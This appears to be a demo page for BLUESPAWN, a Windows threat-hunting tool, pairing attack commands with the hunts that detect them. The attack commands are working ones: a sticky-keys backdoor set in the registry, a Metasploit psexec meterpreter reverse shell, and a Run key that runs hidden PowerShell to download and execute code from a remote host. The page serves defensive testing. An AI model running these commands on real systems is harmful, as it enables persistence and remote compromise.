# Examples of BLUESPAWN in Action
The below sections will outline a variety of commands/methods that can be used to get BLUESPAWN to trigger an alert to showcase how the program operates.

**NOTE:** Windows Defender or other security products running on the system may block the malware even more BLUESPAWN can pick it up. We recommend only running these tests on a clean, **NON-PRODUCTION** system, ideally with no other anti-virus if you are evaluating/demonstrating BLUESPAWN.

### Monitor Mode
You can launch monitor mode in one window and leave it open while performing any of the below attacks to generate alerts that was as well.
```cmd
.\BLUESPAWN-client-x64.exe --monitor --level Normal --reaction=log --log=console,xml
```

## T1015 - Accessibility Features

Install a sticky keys backdoor
```cmd
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /t REG_SZ /d "c:\windows\system32\cmd.exe"
```

Perform a Hunt with BLUESPAWN for T1015
```cmd
.\BLUESPAWN-client-x64.exe --hunt --level Normal --hunts=T1015 --reaction=log,remove-value --log=console,xml
```

## T1055 - Process Injection

Launch a Meterpreter beacon on the target, for example, using PsExec with valid credentials
```bash
sudo msfconsole
use exploit/windows/smb/psexec
set RHOSTS 172.17.50.136
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST YOUR_IP
set LPORT 4444
exploit

<spawning of a meterpreter beacon>

ps # find the PID of a target process to migrate to such as explorer.exe
migrate PID
```

Perform a Hunt with BLUESPAWN for T1055
```cmd
.\BLUESPAWN-client-x64.exe --hunt --level Normal --hunts=T1055 --reaction=log,carve-memory --log=console,xml
```


## T1060 - Registry Run Keys / Startup Folder

Configure a malicious run key
```cmd
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run /v Payload /d "powershell.exe -nop -w hidden -c \"IEX ((new-object net.webclient).downloadstring('http://172.20.243.5:80/a'))\"" /f
```

Perform a Hunt with BLUESPAWN for T1060
```cmd
.\BLUESPAWN-client-x64.exe --hunt --level Normal --hunts=T1060 --reaction=log,remove-value --log=console,xml
```